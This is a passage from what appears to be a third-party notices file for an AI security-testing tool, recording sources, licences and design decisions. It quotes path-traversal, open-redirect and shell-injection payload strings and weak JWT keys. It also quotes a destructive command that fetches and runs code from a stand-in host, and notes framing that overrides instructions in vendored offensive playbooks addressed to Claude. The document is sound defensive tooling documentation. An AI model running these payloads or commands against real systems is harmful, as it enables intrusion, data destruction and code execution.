- tuhh-softsec/microSecEnD (Apache-2.0 per its LICENSE file, whose header says "Copyright 2021 Google LLC", apparently inherited from a template; `63653e0`): **34 data files copied unmodified** into `third_party/microsecend/` (for each of 17 microservice apps, the annotated dataflow diagram JSON and the rules/verdicts JSON), with LICENSE and a NOTICE that carries the citation the authors ask for (Schneider, Ozen, Chen, Scandariato, MSR 2023). Used by `eval/microsecend.py` as independent labels for module 2 (425 cells).
- michenriksen/drawio-threatmodeling (MIT, Copyright (c) 2018 Michael Henriksen, `0e94e31`): **two example diagrams copied unmodified** into `third_party/drawio-threatmodeling/` with LICENSE.txt and a NOTICE, used as real draw.io files in `tests/test_drawio.py`.
- Module 4 rules added 2026-11-06 (`rules/*-security.yaml`, `secai/polyglot.py`): **no rule text was copied**; each rule is written from the public behaviour of the language, framework or API it describes. Sources consulted for *which constructs matter*, ideas only: Bandit and eslint-plugin-security (Apache-2.0), WordPress Coding Standards and Psalm and Progpilot (MIT), eslint-plugin-no-unsanitized (MPL-2.0), find-sec-bugs, njsscan, SpotBugs (LGPL), Trail of Bits semgrep-rules (AGPL), phpcs-security-audit and VIP coding standards (GPL), the OWASP Cheat Sheet Series and ASVS (CC BY-SA). Two of the four research agents wrote their licence statements from memory without opening the files, so none of these licences was relied on: nothing is copied.
- Pygments (BSD-2-Clause, https://pygments.org): a **runtime dependency**, not copied. `secai/languages.py` uses its lexers to recognise a file's language by name and content and to tokenise a file, so that no list of languages or suffixes is kept in secai.

### Path and redirect payload corpora (2026-11-10)

The traversal-depth/encoding list and the open-redirect filter-bypass forms in `secai/oracles.py` (`_UP`, `_TARGETS`, `_SENSITIVE_NAMES`, `_REDIRECT_FORMS`) are attack strings, not
creative text or code: each one is the one or near-only way to express that technique (`../`, `%2e%2e%2f`, `//host`, `..;/`), so copyright does not attach to them the way it
does to a function body or a paragraph of prose. Read for which forms matter, verbatim where quoted here since nothing turns on the wording: `zaproxy/zap-extensions`
(Apache-2.0, `PathTraversalScanRule.java`: the Windows/`*NIX`/WEB-INF payload families and their evidence regexes, e.g. `root:.:0:0`, `\[drivers\]`, `</web-app>`) and
`swisskyrepo/PayloadsAllTheThings` (no licence statement found on the page as read; used for which bypass forms exist, not copied: `....//`, `%252e%252e%252f` double encoding,
`%c0%ae%c0%ae%c0%af` overlong UTF-8, `..;/` reverse-proxy form; `//host`, `https:host`, `host@trusted`, `trusted.host.evil` for open redirect).

### Command-injection payload corpus (2026-11-10)

The shell injection separators in `secai/oracles.py` (`_SHELL_FORMS`) are attack strings, not creative text: `;`, `|`, `&&`, `&`, a backtick, `$()`, a bare newline, and
`cmd.exe`'s `set /a`. Public, standard forms; the detection itself (multiply two random numbers inside the separator, confirm the product and not the factors, reproduced
twice) was written for secai, not copied from any source.

### VAmPI (2026-11-10)

erev0s/VAmPI (MIT): the public Docker image `erev0s/vampi:latest` run unmodified for `eval/oracle_vampi.py` (an out-of-sample measurement, nothing copied into this
repository); its source files (`config.py`, `models/user_model.py`) were read, not copied, to confirm which weakness is gated by its `vulnerable` flag and which is not.

### Weak JWT signing keys (2026-11-10)

`_WEAK_JWT_KEYS` in `secai/oracles.py` is a short list of default/example HMAC keys seen across tutorials and starter code (`secret`, `changeme`, `random`, and similar);
public, well-known strings (CWE-321), not copied from any one wordlist.

### Comparison-proof discipline for module 5 (2026-11-10)

`secai/agents.py` (`COMPARISON_CWES`, the new `scan_gate` check) and the matching `JUDGE_SYSTEM`/`AGENT_SCAN_SYSTEM`
wording were written for secai, not copied: the idea that a finding of this kind needs a cited control exchange, not
just the triggering one, was read from usestrix/strix's system prompt (Apache-2.0, `third_party_strix/strix/agents/
prompts/system_prompt.jinja`, the "HTTP EVIDENCE" rule: "the request that triggers the vulnerability plus the
baseline/control request it differs from").

### PR-review diff scope, from Strix's diff skill (2026-11-10)

`secai/pr_review.py` `SYSTEM`'s new paragraph on diff scope (a pre-existing sink the diff newly reaches, a shared
control weakened at sibling call sites, a control the diff removes being a finding with no new code to point at) is
rewritten in secai's own words, not copied, from reading `third_party_strix/strix/skills/scan_modes/diff.md`
(usestrix/strix, Apache-2.0, vendored unmodified at `third_party/strix/skills/scan_modes/diff.md` alongside it).

### Eleventh research round (2026-11-11): four parallel surveys, one module each, licence read from each fetched LICENSE file

Looking for new source material across all four modules, now that ~10 earlier rounds have covered most obvious
ground. Net result: one real addition (graphql-cop, above); everything else examined was either already covered,
too tightly coupled to its own unrelated framework to lift out, architecturally mismatched to secai's sandbox, or
failed the licence bar. Recorded here, including the negative results, so the ground is not re-walked next time.

**Vendored:** dolevf/graphql-cop (MIT) - see the table above.

**Read, NOT vendored (architecture mismatch, not a licence problem):**
- defparam/smuggler (MIT, (c) 2020 Evan Custodio) - its CL.TE/TE.CL/TE.TE mutation-matrix generation logic needs
  raw-socket control over duplicate/conflicting Content-Length and Transfer-Encoding headers and exact byte
  framing; `TargetHTTP._send` goes through `urllib.request` inside a `docker exec`'d script, which normalises
  headers and cannot produce the ambiguous framing the technique depends on. A genuine request-smuggling oracle
  would need a different transport (raw sockets) before this is revisitable; not attempted this round.
- Hackmanit/Web-Cache-Vulnerability-Scanner (Apache-2.0) - its unkeyed-header/cache-buster catalogue is real and
  usable license-wise, but secai's module 5 sandbox is one container with no cache/CDN layer in front of it, so
  there is nothing for a cache-poisoning oracle to poison. Revisit only if the sandbox ever puts a cache in front
  of the target.
- doyensec/inql (Apache-2.0) - query-depth/batching-attack generation overlaps graphql-cop's `dos_batch.py`
  (already read, not vendored: DoS-class, not a clean confirm/deny oracle signal) and `dos_alias_overloading.py`;
  no additional, distinct, vendorable technique over what graphql-cop already gave.
- jmanico/grim-prompter (MIT, (c) 2026 Manicode Security, 411 stars, active) - a large (405-file), genuinely
  well-written library, but every file read (`helpers/evidence-guide.md`, `reference/scope-and-evidence-pattern.md`,
  `methods/csa-maestro.md`, `methods/linddun-go.md`) turned out to be a role-prompt for grim-prompter's OWN
  multi-stage pipeline (`SYSTEM_UNDER_REVIEW.md` bundles, `method-<name>.json` envelopes, stable record IDs,
  revision/parent lineage, tombstones) - the actual threat-modeling content is a small fraction of each file, the
  rest is bookkeeping protocol secai has no equivalent of and does not need. Lifting a method file in would import
  mostly irrelevant schema text for no benefit; the generic ideas worth keeping (a stable per-fact evidence label,
  "a path is a locator, not proof it was read", keeping caller claims/proposed designs/observations in separate
  categories) are already closer to what `secai/threat_grounding.py` and the Coverage `evidence_probe_ids` design
  (this same day, `keep_coverage_cited`) do than to anything worth copying from this source.

**Skipped (licence):** s0md3v/Arjun (AGPL-3.0), aliasrobotics/cai (proprietary research/non-commercial licence for
the actual agent logic, MIT only for a thin forked slice), PortSwigger Turbo Intruder / racepwn (licence
unverified - not fetched, treated as non-permissive by default), mozilla/eslint-plugin-no-unsanitized (MPL-2.0),
CIS Controls (CC BY-NC-ND 4.0), OWASP Threat Modeling Cheat Sheet (CC BY-SA 4.0, same exclusion as
OpenThreatModel). Checkov/Terrascan/KICS (all Apache-2.0, confirmed) and tfsec (Apache-2.0, confirmed but
archived/merged into Trivy) were read but skipped as a poor fit: IaC manifests are a different artifact class from
the call-site/sink model `secai/sinks.py` and `secai/polyglot.py` are built around.

**Idea-only (permissive, but technique not text - nothing copied):** facebook/pyre-check's Pysa taint-config
vocabulary and protectai/vulnhuntr's caller/callee-expansion technique (AGPL-3.0, so idea only regardless) for
`secai/call_context.py`; ipa-lab/hackingBuddyGPT's in-context-learning agent loop for `secai/agents.py`;
OWASP CSRFGuard's (BSD-3-Clause) synchronizer-token model for a future missing-CSRF oracle; OWASP MASVS and
Proactive Controls (both CC BY-SA 4.0, confirmed) - usable like ASVS was, but MASVS only matters if mobile
support becomes a real goal and Proactive Controls duplicates ASVS/OSPS/SSDF already vendored, so neither was
pulled in.

**Nothing new found:** module-1/2 labelled design-doc datasets beyond cncf-tag-security/microSecEnD (the EVerest
dataset's licence could not be pinned to one authoritative source - CC BY 4.0 on one record, Apache-2.0 claimed
elsewhere - and it is a narrow embedded/IoT case study besides); module-3 threat-model-quality benchmarks beyond
ACSE-Eval; coverage-ledger/negative-space prior art beyond what secai already has.

### nikto, installed from source, not apt (2026-11-10)

`docker/scanner.Dockerfile` now clones `sullo/nikto` (GPL-2.0, pinned tag `2.6.1`) directly from GitHub instead
of `apt-get install nikto`: Debian has never packaged nikto (confirmed with `apt-cache search nikto` inside the
image - zero results), so the previous Dockerfile could not have built successfully since it was written. The
invocation (`nikto -h <target> -Format json`, parsed by `parse_nikto`) and licence are unchanged from the
existing THIRD_PARTY_NOTICES.md entry for it.

### SnailSploit/Claude-Red, copied unmodified into secai's own data tree, plus two ideas rewritten for secai (2026-11-14)

All 79 `SKILL.md` files of SnailSploit/Claude-Red (MIT, (c) 2024-2025 SnailSploit / Kai Aizen, commit
`fd81441b613c7d4fab39256720a31c96859d138b`) are copied unmodified into `policies/claude_red_skills/` - secai's own
data tree, the same place ASVS/OSPS/SSDF/MCSB data already lives, rather than a separate `third_party/` subtree;
`third_party/claude-red/LICENSE` holds the required licence text (the pattern already used for `pr-agent`,
`reviewdog`, `reviewbench` and others above: a licence-only folder under `third_party/`, the actual content inside
secai's own directories). Two upstream formats coexist in the source repository itself, not a secai choice: 51 files
use native Claude-Skills frontmatter (`---\nname: offensive-x\ndescription: "..."\n---`); 27 files (each migrated,
per its own `Source:` line, from the same author's `SnailSploit/offensive-checklist`) use an older `# SKILL:
.../## Metadata/## Description/## Instructions for Claude/## Full Methodology` layout with no frontmatter at all.
`secai/skill_lib.py`'s `_claude_red_entries` reads both without altering either: every catalogue key is the skill's
own directory name (unique across all 79, already `offensive-`-prefixed, so it cannot collide with a Strix or
secai-authored key), and the description comes from the `description:` field or the `## Description` section
depending on format. A framing constant, `CLAUDE_RED_FRAMING`, is prepended whenever the text is served
(`skill_text`): it states plainly that this is third-party material, not secai's own writing, and explicitly names
and overrides the older format's own "Instructions for Claude: load and apply the full methodology... track
completed items" - that section addresses a general-purpose agent, not secai's, which still decides what it may do
from its own tools and limits regardless of what a copied playbook tells it to do.

Most topics already existed in Strix's library under a different name (SQLi, XSS, SSRF, SSTI, XXE, IDOR, file
upload, RCE, deserialization, race conditions, request smuggling, open redirect, GraphQL, business logic, JWT,
OAuth, mass assignment) and are kept as separate catalogue entries rather than merged or deduplicated across the two
independent third-party sources. The remainder (wireless, Active Directory, mobile, IoT/hardware, binary exploit
development, fuzzing, C2, physical/social engineering) describe capabilities secai's architecture does not have -
one agent, an HTTP-only sandbox, no wireless/AD/mobile/binary target - kept for catalogue completeness only, same
reasoning already applied to four of Strix's own groups. Not wired into `policies/scan_categories.yaml`'s
planning/judging mechanism (that stays scoped to Strix's `vulnerabilities` group and secai's own two skills, whose
section headings it expects); reachable only through the agent's general `get_skill` tool, same as most of Strix's
non-`vulnerabilities` groups already are.

Separately, two ideas from Claude-Red - `waf-bypass` and `parameter-pollution` - were additionally rewritten, not
just copied, as `policies/secai_skills/vulnerabilities/waf_bypass.md` and `parameter_pollution.md`: same frontmatter/
section format as Strix's skills (`## Attack Surface`, `## Key Vulnerabilities`, `## Testing Methodology`,
`## Validation`, `## False Positives`), written for secai, genuinely secai's own prose, since these two needed to
participate in `policies/scan_categories.yaml`'s planning/judging mechanism (which the raw copies above do not).
`request_tampering` lists `parameter_pollution` alongside its existing skills (its hint already described HTTP
parameter pollution in secai's own words before this skill file existed to back it); `waf_bypass` is catalogue-only,
since it is a delivery technique for another weakness's payload, not itself a vulnerability class the planner tests
for.

**Follow-up the same day:** asked whether Claude-Red's content is actually used, not just reachable. It was not -
`secai/skill_lib.py` now auto-injects real Claude-Red content wherever a genuine signal exists (`_STACK` gained
entries for `offensive-ai-security`, `offensive-crypto-attacks`, `offensive-tls-attacks`, `offensive-cloud`,
`offensive-k8s-attacks`; `_FILE_MARKERS` detects CI/CD, supply-chain and container topics by file presence, since
those are config files `secai/polyglot.py` itself judges as not-code, invisible to the existing content-regex path;
`offensive-api-abuse`/`offensive-api-security` are always included for `agent_scan`, since that agent always tests
an HTTP API), falls back to the whole file when a Claude-Red entry has none of the section headings `preload_notes`
looks for (true of most of its 79 files), and puts a condensed index of the full 156-entry catalogue directly in
the task (`skill_index`) so the model never has to spend a call just to see what exists - closing the gap a 2026-11-09
measurement found (a small model called `get_skill` once, with no name, and then read no skill at all). The ~50 of
Claude-Red's 79 files with no detectable signal in an HTTP-only sandbox (wireless, Active Directory, mobile,
IoT/hardware, binary exploit development, fuzzing, C2, physical/social engineering) stay reachable only by name,
honestly: there is no automatic trigger for "this web target needs a wireless assessment".

### Five new oracles from pentest-ai, idea only (2026-11-14)

`secai/oracles.py` gained `trusted_header_bypass`, `host_header_poisoning`, `mass_assignment`, `stored_xss`,
`sequential_idor`. Idea from 0xSteph/pentest-ai (MIT, `engine/oracles.py`, read at commit current as of
2026-11-14: `_build_trusted_header_oracle`, `_build_host_header_oracle`, `_build_mass_assignment_oracle`,
`_build_stored_xss_oracle`, `_build_sequential_idor_oracle`) - the differential/control discipline each check
uses (with-header vs without, poisoned vs legitimate host, privileged-vs-control re-read, raw-vs-escaped canary,
distinct-content-from-one-session), not its code: pentest-ai's checks are built on its own `recipe`/`session`/
async shape and a known-schema identity-field extraction (for IDOR); secai's rewrite is synchronous, built on
this file's `send`/`Resp`/`OracleResult` shape, and `sequential_idor` reads distinctness through the existing
`differs()` helper instead of parsing an identity field, so it needs no assumption about response shape. See
each function's docstring for the specific idea credited. `samples/vuln_shop/app.py` and `vuln_shop_fixed/app.py`
gained five matching routes (V14-V18: an admin dashboard trusting `X-Forwarded-For`, a password-reset link built
from `X-Forwarded-Host`, a profile update binding an unintended `role` field, unescaped product reviews, and
sequential invoice ids with no ownership check) and an `invoices` table in both apps' seed data, written for
secai, not copied, to measure the new oracles the same way `eval/oracle_eval.py` already measures the first
thirteen (recall 14/14 on the vulnerable build, 0/28 false confirmations on the fixed twin and the safe probes).

### Two more gosec-inspired Go rules, and a Semgrep-taint-tracking-inspired sanitizer exclusion (2026-11-26)

`rules/go-security.yaml` gained two rules from a fresh read of gosec's public G-code list (securego/gosec,
Apache-2.0, https://github.com/securego/gosec#available-rules - idea only, no gosec source copied; gosec itself
is AST/SSA based, these are hand-written Semgrep patterns): `go-zip-slip` (gosec **G305**, CWE-22 - a
`archive/zip` entry's `Name` joined into a destination path with `filepath.Join` without stripping directory
components lets a crafted archive entry such as `"../../etc/passwd"` write outside the destination directory)
and `go-decompression-bomb` (gosec **G110**, CWE-409 - `io.Copy` reading straight from a `gzip.NewReader` with
no size limit lets a small compressed input expand without bound). Both stay one-hop and non-taint, the same
bar every other rule in this file uses: `go-zip-slip` matches the `for range $ZR.File { ... filepath.Join($DEST,
$F.Name) ... }` shape directly (not proving `$ZR` came from an untrusted upload) and `go-decompression-bomb`
tracks the reader variable from `gzip.NewReader(...)` to the very next `io.Copy` call only, the same single-
variable-assignment hop `python-security.yaml`'s `xpath-built-from-string` already uses. Two gosec categories
were looked at and rejected again this round, for the reasons already recorded at the top of
`rules/go-security.yaml`: **G104** (unhandled error on a security-relevant call - a one-hop regex cannot tell an
ignored `err` from one checked two lines later or by a helper) and **G101** (hardcoded credentials - Go still has
no single idiomatic "the app secret" call; the existing `hardcoded-cred` name-based lead in
[`secai/polyglot.py`](secai/polyglot.py) already covers this at lower confidence, no new Semgrep rule added).

Separately, `subprocess-shell-true` in `rules/python-security.yaml` (CWE-78) gained a `pattern-not-regex` that
excludes a `shell=True` call whose text also contains `shlex.quote(...)`. The idea - not any copied rule text -
is Semgrep's own public design concept of a *sanitizer* (a function whose output is safe to use even though its
input was not); `shlex.quote` wrapping an interpolated piece of a shell command is the one widely-idiomatic,
one-hop-detectable sanitizer for this sink. A matching Go sanitizer was investigated for `go-command-injection-
shell` (whether an argument had passed through `regexp.MustCompile(...).MatchString` validation) and rejected:
unlike `shlex.quote`, that validation call is rarely adjacent to the `exec.Command` call it protects, so a
one-hop textual check would mostly miss it or mismatch an unrelated regex check elsewhere in the function - no
change was made to that rule this round.

Validated with hand-written fixtures and `semgrep --validate` / `semgrep --config ... --json` directly (not just
pytest): see `tests/test_rules.py::test_go_zip_slip_flags_unstripped_name_not_filepath_base`,
`::test_go_decompression_bomb_flags_unbounded_copy_not_limit_reader` and
`::test_subprocess_shell_true_does_not_flag_shlex_quote_wrapped_arguments`.

### Same sanitizer-exclusion idea checked against JavaScript and Java, one added, one investigated and rejected (2026-11-26)

Following on from `subprocess-shell-true`'s `shlex.quote` exclusion above, `js-command-injection` in
`rules/javascript-security.yaml` (CWE-78) gained one small `pattern-not-regex` for the npm `shell-quote` package's
`quote(...)`, textually adjacent in the same `exec`/`execSync` call - again Semgrep's own public *sanitizer*
design concept, not any copied rule text or package source. Node has no stdlib equivalent of Python's `shlex`, so
this is a narrower, package-specific idiom rather than a stdlib-wide one. The more impactful, more tractable
distinction - using `execFile`/`spawn` with an argument array instead of `exec`/`execSync` with a shell string -
needed no rule change at all: it was already there by construction, since the rule only ever matches
`exec`/`execSync`, confirmed with a fixture (`tests/test_rules.py::test_js_command_injection_ignores_execfile_spawn_arrays_and_shell_quote`).

For Java, `PreparedStatement` with a `?` placeholder (the real idiomatic SQL-injection fix) and a `ProcessBuilder`
command list built from separate array elements (the real idiomatic command-injection fix) were checked against
`java-sql-injection-concat` and `java-command-injection-concat` in `rules/java-security.yaml` and found to already
not be false positives, because both rules only match when the query or command *text itself* is built by string
concatenation - no rule change was needed, and no external idea is credited here since this is how the rules
already worked from first principles, not something borrowed from outside. A blanket "PreparedStatement is safe"
exclusion was deliberately NOT added: a `PreparedStatement` whose own SQL text is concatenated is still genuinely
vulnerable (the class name is not a sanitizer), and the existing rule already catches that case correctly -
adding such an exclusion would have introduced a false negative. See
`tests/test_rules.py::test_java_sql_and_command_injection_concat_already_ignore_the_idiomatic_safe_forms`.

## Ideas from three 2026 PR-review papers (adopted AI review; no code, text or data copied)

`secai/pr_counterfactual.py` takes the idea of an *intervention check* from CIVER (arXiv:2610.36010: a genuine defect responds to a targeted
repair and stays stable under an unrelated change) and the point about *attribution* from "From Verdict to Diagnosis" (arXiv:2608.25730: a
block can come from an issue that is not the target defect). `eval/pr_rewrites.py` and `eval/pr_robustness.py` take the idea of an attacker who
changes what the reviewer reads but not what the code does from "Adaptive Code Revision Attacks on AI Pull Request Reviewers"
(arXiv:2610.05399). Only the abstracts of these papers were read; none of their code, prompts, benchmarks (SWE-Review-Bench, MalPR-Bench,
AFCRA-Bench) or results are used or reproduced here, and the implementations are written from scratch. A.S.E 2.0 / CASE-Bench
(arXiv:2611.06294) was looked at and not used (see docs/changelog.md).

### ARTEX, idea only, no code copied (2026-11-28)

`secai/oracles.py` (`OracleResult.artifact`), `secai/models.py` (`ScanFinding.chained_from`, `ScanReport.graph`) and `secai/exploration_graph.py`
take ideas from ARTEX (BaaRai/ARTEX, AGPL-3.0, the actively maintained community continuation of Autumn-27's original - shallow-cloned to a
scratch directory and read: `README.md`, `docs/ARCHITECTURE.md`, `RSI.md`, and parts of `agent/finding_workflow.go` / `agent/coverage_ledger.go`
/ `guard/` for orientation; no file was run and no line of its Go code is reproduced here).

ARTEX's dual-graph design keeps a worker's output anchored into a shared exploration graph instead of sealed inside the task that produced it,
so a later step can read and reuse it. secai's rewrite is narrow and bounded by comparison: one `dict` field on a confirmed `OracleResult`
(`jwt_weak_key_forgery`'s forged token/cracked key, and `mass_assignment`/`cross_identity_write`'s escalated seeded identity - nothing minted,
just a cookie jar already kept per identity), one `list[str]` provenance field on `ScanFinding`, and a `scan_gate` check that a claimed
`chained_from` must cite a request an already-`confirmed` oracle call actually made - no planner, no todolist, no multi-goal autonomy, and
nothing that reaches outside the single sandboxed target a scan already runs against.

`secai/exploration_graph.py` takes the asset-graph/exploration-graph-with-anchors SHAPE, not ARTEX's live, agent-authored construction of it:
secai's graph is built by CODE, deterministically, after a scan finishes, from records `scan_gate`/`keep_cited`/the oracle layer already
verified - the model never asserts a graph edge.

`secai/retester.py` takes the idea of a retester role (re-run a finding, record Still reproducible / Fixed / Cannot confirm) from ARTEX; not
its mechanism, which was not read in enough detail to reproduce. This rewrite replays a finding's own cited HTTP request SEQUENCE (secai's own
`TargetHTTP`/`docker_transport`/`running_target`, already used elsewhere for module 5a's unrelated `--fixed` flow) against a fresh, separate
instance of a supplied fixed build, then rechecks the finding's `evidence_quote` - a narrower mechanism than whatever ARTEX's own retester does,
and explicit about what it cannot yet retest (a finding confirmed by `run_oracle` alone, with no supporting quote).

`secai/oracles.py`'s `_vaudenay_decrypt_block`/`_vaudenay_decrypt`/`_vaudenay_forge` (the full CBC padding-oracle decrypt/forge, opt-in on the
existing `padding_oracle` check) are NOT from ARTEX - ARTEX does not describe or implement this attack. They implement Serge Vaudenay's
published 2002 algorithm ("Security Flaws Induced by CBC Padding - Applications to SSL, IPSEC, WTLS...") directly, with no other project's code
read or copied; this is a self-extension of secai's own existing oracle, revisiting an earlier "too expensive to attempt" decision from
docs/related_work.md §25 after the user asked for the fuller architecture, by gating it behind an opt-in flag and its own request budget
instead of running it by default.

`secai/agents.py`'s `agent_scan_planned` (`secai scan --agent --planner`, opt-in) takes ARTEX's planner/worker split and durable todolist
(a planner dispatches intents; a worker claims one, executes it, writes back; the todolist is retained across rounds) at the idea level -
not ARTEX's multi-goroutine, Postgres-backed engine. This is one process, one shared `TargetHTTP`, planner and workers called in sequence,
and a todolist that is a plain Python list the orchestration itself maintains (never the planner's own restated account of it). Reuses
secai's own `Budget`/`BudgetExhausted` (already built for `secai all --agent`) to share one spend pool across every worker, and the same
`run_oracle`/`http_request` tools and proof discipline (`PROOF_DISCIPLINE`, factored out of `AGENT_SCAN_SYSTEM` so it is written once and
shared, not duplicated) the existing single-loop `--agent` mode already uses.

See docs/changelog.md (2026-11-28, all entries) and docs/related_work.md §24-25 (including what was deliberately NOT ported, with reasons)
and README.md "Scope of module 5" for the full account of this round of adoption.

### ARTEX, first real code port (2026-11-29, under secai's own AGPL-3.0-or-later)

`secai/argv_rules.py` is a line-level port of ARTEX's `intercept/argv.go` (itself credited there as "a port of cyberstrike's
BashArity") - the argv-prefix model (derive the program-plus-subcommand prefix of a single, literal, unexpanded simple Bash
command; refuse everything else - lists, pipelines, subshells, redirections, prefix assignments, wrapper programs, every kind
of expansion/substitution) and its full test corpus, translated into `tests/test_argv_rules.py` (92 cases, all passing).
Re-implemented from scratch: ARTEX parses with a real Bash AST library (`mvdan.cc/sh/v3/syntax`); this uses a hand-written
character scanner instead, deliberately more conservative on edge cases it cannot reason about identically (see the module's
own "Known divergences from ARTEX" note). Wired as an opt-in allow-list for `secai scan --agent --shell` (`--shell-allow`),
a second, independent restriction inside the sandbox the container boundary alone does not provide. Everything ARTEX-derived
before 2026-11-29 remained idea-only (see the entries above and docs/related_work.md §24-26); this is the first piece where
real logic, not just an idea, crossed over - made possible by secai's own LICENSE (see "secai's own licence" above).

`secai/finding_fingerprint.py` takes the ALGORITHM SHAPE of ARTEX's `FindingFingerprint` (agent/finding_fingerprint.go: a
deterministic SHA-256 fingerprint from three axes - vuln class, asset, endpoint+params - empty when any axis is ambiguous)
but not its free-text regex extraction: `ScanFinding` already carries `cwe`/`entry_point` as structured fields, so only a
best-effort parameter-name regex (adapted from ARTEX's `fpParamRe`) was kept. Used by the new `secai scan-diff` CLI command
to compare two independent scan runs. See docs/related_work.md §26 and docs/changelog.md (2026-11-29).

`secai/risk_score.py` is a line-level port of the Bash-command branch of ARTEX's `ScoreRisk` (intercept/risk.go) - pattern-
based risk scoring (destructive commands, privilege escalation, reading secrets, exfiltration, reverse shells, network
scanners, file writes), verified against ARTEX's own `intercept/risk_test.go` corpus (the Bash/shell_send cases - 38 tests,
translated into tests/test_risk_score.py, all passing). ARTEX's Write/Edit/WebFetch/MCP branches were not ported: secai has
no tool shaped like them (each of secai's own tools is already gated in a way specific to it - see the module's own
docstring). Wired as a second, independent signal for `--shell` alongside `secai/argv_rules.py`'s allow-list (`--shell-
max-risk`), and always reported back for visibility regardless of whether a threshold is set.

`secai/models.py`'s `DiscoveryArtifact`/`DiscoveryWordlistRun` and `secai/dynamic_scan.py`'s `is_route_discovery_risk_area`/
`keep_discovery_coverage_honest` port ARTEX's `discovery_gate.go` (AGPL-3.0): the 5-check requirement before a route/
endpoint-space-exhausted claim may rest on `no_issue_found`/`ruled_out`. ARTEX's cross-host claim-text matching (needed
because one ARTEX task can span many company assets) was not ported - one secai scan always has exactly one target, so
only the artifact/risk-area-name shape was. Closes a real, previously-unguarded gap: nothing in secai's existing pipeline
caught an agent concluding "the whole route space is exhausted" from a handful of guessed paths in self-discovery mode
(`--agent` with no `--review` map), unlike a route a GIVEN map already names, which `enforce_entry_point_coverage` already
holds the agent accountable for.

`secai/capability_ledger.py` adapts ARTEX's `agent/capability.go` (its `record_capability` tool, ARTEX issue #613): the
MODEL (`verb`/`object`/`held`/`closed` status, `consumes`/`gains` labels on an Intent and `closed_capabilities` on a
PlannerOutput - `secai/agents.py`) but not the self-attestation. ARTEX trusts its agent to call `record_capability`
directly, marking its own capability "held" with evidence/confidence text it wrote itself; secai does not let a model
self-attest ground truth anywhere else in this codebase (`scan_gate`, `keep_cited`, every `run_oracle` design), so a
capability here only becomes `held, verified=True` once the ORCHESTRATOR (`agent_scan_planned`, not the planner or
worker) sees the oracle layer itself confirm the finding that earned it - the planner's `gains` declaration is a plan
annotation, never taken on faith. ARTEX's "required" status and its env-var-gated tool-call rejection were not ported
(see the module's own docstring for why); `SECAI_CAPABILITY_STRICT`/`--capability-strict` is secai's own equivalent
decision point instead - skip dispatching a bad intent outright rather than warning and continuing (shadow, the
default). Unmeasured against a live LLM; see docs/related_work.md §27 and docs/changelog.md (2026-11-29).

`secai/argv_rules.py`'s `_WRAPPERS` set is expanded, crediting ARTEX's `intercept/argv_compound.go`
(`isShellWrapper`/`wrapperSpecs`) for the list of program NAMES that transparently relay a wrapped command
through their own argv or a `-c`/`-S`-style command string (every shell's `-c`, `sudo`/`doas`, `timeout`/
`nice`/`nohup`/`ionice`/`taskset`/`chrt`/`setsid`/`stdbuf`/`watch`, `flock`/`parallel`/`xargs`/`strace`/
`ltrace`/`chroot`/`busybox`) - NOT its unwrap-and-recheck MECHANISM (the 1156-line AST walker that re-parses
and re-checks a wrapper's embedded payload against the same rule). ARTEX needs that mechanism because its
policy is permissive-by-default (allow unless a deny/ask rule matches, even buried inside a wrapper); secai's
`--shell-allow` is fail-closed (match an exact prefix or refuse), so the equivalent fix is simpler: refuse any
of these wrapper programs outright, the same treatment the original 5 entries (`command`/`builtin`/`env`/
`exec`/`eval`) already had. Also adds a `find`-specific guard (crediting ARTEX's own `findExecMatches`, which
treats `find` separately from its generic `wrapperSpecs` table for the same reason): `find` stays allow-listable
(it is a genuinely useful recon tool, in `ARGV_ARITY` by default), but a `-exec`/`-execdir`/`-ok`/`-okdir`
clause is refused, since `find /tmp -exec rm -rf /important \;` needs no `{}` and no shell metacharacter at all
to reach `rm`. Closes a real gap: before this, `--shell-allow '["bash"]'` (a plausible real entry) matched
`bash -c "rm -rf /; curl evil.example/x | sh"` via `argv_prefix() == ["bash"]` and let the entire payload
through unchecked, and the same was true of `find -exec`, `sudo`, `timeout`, and some 20 other wrapper
programs. See docs/related_work.md §28 and docs/changelog.md (2026-11-29).

### A full survey of ARTEX's remaining 113K lines, 2026-11-29: five small, bounded ideas adopted

After §28 closed the last explicitly-surveyed candidate, the user asked whether "the whole architecture" had
been copied - it had not (2 of 29 packages touched). Four parallel research passes then read every remaining
ARTEX package; most of it (the `server` HTTP API, `db`'s multi-tenant schema, `intercept`'s human-approval
"Judge" and pin-at-dial-time, `egress`'s noise governor, `notify`/`chatbridge`/`sidequestion`'s human-operator
channels, `evidence`/`archivestore`'s cross-run blob store, `traffic`'s MITM proxy, `web`/`extension`) is
confirmed structurally inapplicable - it solves problems a long-running, multi-tenant, human-approved server
has that a one-shot, single-target, unattended CLI scan does not. Full survey notes: docs/related_work.md §29.
Five small, bounded ideas WERE genuinely portable, each adopted idea-only (algorithm/insight, not Go code -
none of these exist as literal translatable source the way argv.go/risk.go/finding_fingerprint.go did):

- **`db/schema.sql`'s `coverage_ledger` "reported" outcome** (its `UNIQUE(task_id, surface, risk_area)` key
  means the SAME lookup that stops a planner re-testing a cleared risk area also stops it re-testing one that
  already produced a finding): secai's planner has no DB/schema to enforce this with, and a new CoverageEntry
  outcome would conflict with the existing, deliberate rule that a risk area covered by a finding gets no
  coverage row of its own (`WorkerResult`'s own docstring) - so the fix is PLANNER_SYSTEM's prompt text itself
  (`secai/agents.py`), the same register as its existing "never repeat ... a coverage row already closed"
  advisory guidance.
- **`agent/bbot_ingest.go`'s discipline** (only typed/validated fields drive anything from an external tool's
  output; free text stays an inert, quoted string) surfaced a real inconsistency while checking it:
  `secai/external_scanners.py`'s `run_scanner` tool was the ONE tool in the whole codebase returning raw,
  unwrapped JSON straight into the model's context - every other tool (`http_request`, `run_oracle`, file
  reads) already goes through `wrap_artifact`'s untrusted-content boundary (secai/llm.py). Fixed by wrapping
  it the same way everything else already is.
- **`agent/tools.go`'s `addFinding` advisory (LLM-judged) dedup**: secai already has a deterministic identity
  for exactly this question (`secai/finding_fingerprint.py`, previously wired only into the standalone `secai
  scan-diff` CLI command comparing two SEPARATE runs) - applied here to the one place within a SINGLE run it
  was not yet used: two different intents in one `agent_scan_planned` run independently rediscovering the
  same weakness no longer double the report under two ids.
- **`agent/terminalreason.go`'s ~10-way worker-termination taxonomy** (budget-cap vs model-error vs hook-
  stopped, each telling the planner something different): adapted down to the one distinction that matters
  for a sequential, non-concurrent loop - `BudgetExhausted` (shared pool genuinely gone, stop everything) vs
  any other `LLMError` (one worker stuck, continue to the NEXT intent instead of aborting the whole remaining
